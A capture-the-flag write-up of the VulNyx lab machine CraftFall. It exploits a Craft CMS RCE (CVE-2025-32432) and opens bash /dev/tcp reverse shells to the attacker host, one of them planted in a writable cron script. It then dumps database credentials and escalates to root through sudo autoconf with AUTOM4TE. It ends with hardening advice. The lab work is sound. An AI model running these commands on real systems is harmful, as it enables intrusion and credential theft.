# VulNyx Write-Up: CraftFall

| Field      | Details                              |
|------------|--------------------------------------|
| Platform   | [VulNyx](https://vulnyx.com/)        |
| Machine    | CraftFall                            |
| OS         | Linux (Debian 13 "Trixie")           |
| Target IP  | `10.0.0.99`                          |
| Author     | Samurai                              |
| Date       | December 21, 2026                    |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration — Craft CMS](#2-web-enumeration--craft-cms)
3. [Initial Access — CVE-2025-32432 (Craft CMS Unauthenticated RCE)](#3-initial-access--cve-2025-32432-craft-cms-unauthenticated-rce)
4. [Post-Exploitation — Config & Database Enumeration](#4-post-exploitation--config--database-enumeration)
5. [Lateral Movement — Writable Scheduled Script](#5-lateral-movement--writable-scheduled-script)
6. [Privilege Escalation — `sudo autoconf` + `AUTOM4TE` (GTFOBins)](#6-privilege-escalation--sudo-autoconf--autom4te-gtfobins)
7. [Summary](#7-summary)

---

## 1. Reconnaissance

Initial port discovery was performed with **RustScan**, followed by detailed service and version enumeration with **Nmap**:

```bash
nmap -A -Pn -T4 -p22,80 10.0.0.99 -oN nmap.out
```

**Open Ports:**

| Port  | Service | Version / Notes                                      |
|-------|---------|------------------------------------------------------|
| 22    | SSH     | OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)       |
| 80    | HTTP    | `Apache/2.4.68 (Debian)` — redirects to `http://craft.nyx/` |

The web server issued a redirect to the virtual host **`craft.nyx`**, so the hostname was added to `/etc/hosts` to resolve it locally:

```bash
echo '10.0.0.99 craft.nyx' | sudo tee -a /etc/hosts
```

---

## 2. Web Enumeration — Craft CMS

Browsing to `http://craft.nyx/` revealed a site built on **Craft CMS**, running version **5.6.16**. This version is affected by **CVE-2025-32432**, a critical unauthenticated remote code execution vulnerability in Craft CMS's asset-transform handling, which allows an attacker to poison a PHP session and have it included as a local file — yielding code execution as the web-server user.

---

## 3. Initial Access — CVE-2025-32432 (Craft CMS Unauthenticated RCE)

A public proof-of-concept for **CVE-2025-32432** (`craftcms_rce.py`) was used against the target. The exploit establishes a Craft session, poisons the session return URL, auto-detects the PHP session path, and includes the poisoned session file to achieve command execution.

**Confirming RCE:**

```bash
python3 craftcms_rce.py -t http://craft.nyx whoami
```

```text
[*] Establishing Craft session ...
[*] Poisoning Craft session return URL ...
[*] Detecting PHP session path ...
[*] Including session file /var/lib/php/sessions/sess_a0771c593db6bdbd3cc65d9ac17b2d22 ...
www-data
```

With confirmed execution as `www-data`, a reverse shell was launched. A listener was started on the attacker host:

```bash
rlwrap nc -nvlp 1337
```

And the payload was delivered through the exploit (wrapped in `bash -c` so the redirection executes correctly):

```bash
python3 craftcms_rce.py -t http://craft.nyx "bash -c 'bash -i >& /dev/tcp/10.0.0.165/1337 0>&1'"
```

**Caught shell:**

```text
connect to [10.0.0.165] from (UNKNOWN) [10.0.0.99] 47188
www-data@Craftfall:/var/www/craft/web$
```

The shell was then upgraded to a fully interactive TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

---

## 4. Post-Exploitation — Config & Database Enumeration

Craft CMS stores its configuration in a `.env` file at the application root. As `www-data` this file was readable and leaked the database credentials and the application security key:

```bash
cat /var/www/craft/.env
```

```text
CRAFT_APP_ID=CraftCMS--b00fa317-e08c-4e3f-b2da-ccd3c813e468
CRAFT_SECURITY_KEY=dIKL60H7TRSJMxoCDXAe1BuugPTe8zN4
...
DB_DATABASE="craftdb"
DB_USER="rudra"
DB_PASSWORD="CraftDB@2026!"
PRIMARY_SITE_URL=http://craft.nyx/
```

A quick look at listening services confirmed MariaDB bound to localhost:

```bash
ss -tulnp
```

```text
tcp   LISTEN 0  80   127.0.0.1:3306   0.0.0.0:*
```

Authenticating to the database with the recovered credentials and dumping the `users` table exposed the Craft `admin` account hash:

```bash
mysql -h 127.0.0.1 -u rudra -p'CraftDB@2026!'
```

```sql
MariaDB [craftdb]> select username, email, password from users;
```

```text
admin | admin@craft.nyx | $2y$13$tGcY9kwIxuY/Hx6NSB3d2.PyRTimDvEIxDPn5qkIjkEJR1WBFZJbS
```

The `bcrypt` (`$2y$13$`) hash proved to be a **dead end** — it did not crack against standard wordlists. Enumeration therefore pivoted from credentials to running processes.

---

## 5. Lateral Movement — Writable Scheduled Script

To find background jobs invisible to a normal process listing, **`pspy`** was transferred to the target and run:

```bash
wget 10.0.0.165/pspy64 -O /tmp/pspy64 && chmod +x /tmp/pspy64 && /tmp/pspy64
```

`pspy` revealed a recurring task executed by **UID 1000** (`zer0arc4`):

```text
2026/12/21 10:19:49 CMD: UID=1000  PID=1645  | /bin/bash /usr/local/bin/zer0arc4-job.sh
2026/12/21 10:20:53 CMD: UID=1000  PID=1656  | /bin/bash /usr/local/bin/zer0arc4-job.sh
```

Inspecting the script showed a benign logging routine — and a note from the box author confirming the intended path:

```bash
cat /usr/local/bin/zer0arc4-job.sh
```

```text
#!/bin/bash
echo "zer0arc4 scheduled task executed: $(date)" >> /tmp/zer0arc4-job.log

#   Hi dude,
#   The machine is almost 70% complete! The actual vulnerability is in Craft CMS 5.6.16 itself.
#   Make sure to escalate to root to fully complete the machine.
#   - zer0arc4.
```

Critically, the script was **writable by `www-data`** while being **executed as `zer0arc4`**. Appending a reverse shell to it hijacks the next scheduled run as that user:

```bash
echo 'bash -i >& /dev/tcp/10.0.0.165/1339 0>&1' >> /usr/local/bin/zer0arc4-job.sh
```

With a listener waiting (`rlwrap nc -nvlp 1339`), the next execution of the task returned a shell as `zer0arc4`:

```text
connect to [10.0.0.165] from (UNKNOWN) [10.0.0.99] 55936
zer0arc4@Craftfall:/$
```

**User flag:**

```bash
zer0arc4@Craftfall:~$ cat user.txt
f9020bb83315a9de45629cf310434d18
```

---

## 6. Privilege Escalation — `sudo autoconf` + `AUTOM4TE` (GTFOBins)

Checking `sudo` privileges for `zer0arc4` revealed passwordless execution of `/usr/bin/autoconf`, and — importantly — a preserved environment variable:

```bash
zer0arc4@Craftfall:~$ sudo -l
```

```text
Matching Defaults entries for zer0arc4 on Craftfall:
    env_reset, mail_badpass, use_pty, env_keep+=AUTOM4TE

User zer0arc4 may run the following commands on Craftfall:
    (root) NOPASSWD: /usr/bin/autoconf
```

`autoconf` honours the **`AUTOM4TE`** environment variable to locate the `autom4te` binary it executes — a known [GTFOBins](https://gtfobins.github.io/gtfobins/autoconf/) vector. Because the `sudoers` policy keeps `AUTOM4TE` across the `sudo` boundary (`env_keep+=AUTOM4TE`), pointing it at an attacker-controlled script causes that script to run **as root** when `autoconf` is invoked under `sudo`.

A small payload script was created and `autoconf` run as root with `AUTOM4TE` redirected to it:

```bash
echo /bin/bash > /tmp/exploit
AUTOM4TE=/tmp/exploit sudo -u root autoconf
```

```text
root@Craftfall:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```

> **Note on the gotcha:** running `AUTOM4TE=/tmp/exploit autoconf` *without* `sudo` only returns a shell as `zer0arc4`, and prefixing `sudo` without preserving the variable prompts for a password. The working invocation sets `AUTOM4TE` in the environment and lets `sudo` carry it through via `env_keep` while executing the NOPASSWD `autoconf` binary as root.

**Root flag:**

```bash
root@Craftfall:~# cat /root/root.txt
b0c8813f766879ea210fdc8cd8c9c85c
```

---

## 7. Summary

| Phase                | Technique                                                          | Result                                   |
|----------------------|-------------------------------------------------------------------|------------------------------------------|
| Recon                | RustScan & Nmap service scan                                      | Ports `22` (SSH), `80` (Apache → `craft.nyx`) |
| Web Enumeration      | Identified Craft CMS 5.6.16                                       | Vulnerable to CVE-2025-32432             |
| Initial Access       | CVE-2025-32432 unauthenticated RCE → reverse shell               | Shell as `www-data`                      |
| Post-Exploitation    | Read `.env`; MariaDB `users` dump                                | DB creds + admin bcrypt hash (uncrackable) |
| Lateral Movement     | Appended reverse shell to a `www-data`-writable cron script run as UID 1000 | Shell as `zer0arc4`; user flag  |
| Privilege Escalation | `AUTOM4TE=<script> sudo -u root autoconf` (GTFOBins + `env_keep`) | Root shell; root flag                    |

### Key Takeaways

- **Patch Craft CMS.** Version 5.6.16 is vulnerable to **CVE-2025-32432**, a pre-authentication RCE. Internet- or lab-facing CMS instances must be kept current and have `CRAFT_DEV_MODE` disabled in production.
- **Protect application secrets.** The `.env` file exposed live database credentials to the compromised web user. Secrets should be scoped so a web-server compromise does not immediately yield database access, and sensitive files kept out of web-readable/writable trees.
- **Never leave privileged scheduled scripts world/service-writable.** `/usr/local/bin/zer0arc4-job.sh` executed as `zer0arc4` but was writable by `www-data`, turning a low-value web shell into a direct user takeover. Scheduled jobs should be owned and writable only by the identity that runs them.
- **Audit `sudo` rules and `env_keep`.** Granting `NOPASSWD` on `autoconf` is root-equivalent, and preserving `AUTOM4TE` via `env_keep` is what makes the GTFOBins technique work. Keep `sudo` command allow-lists minimal and avoid preserving environment variables that tools use to locate executables.
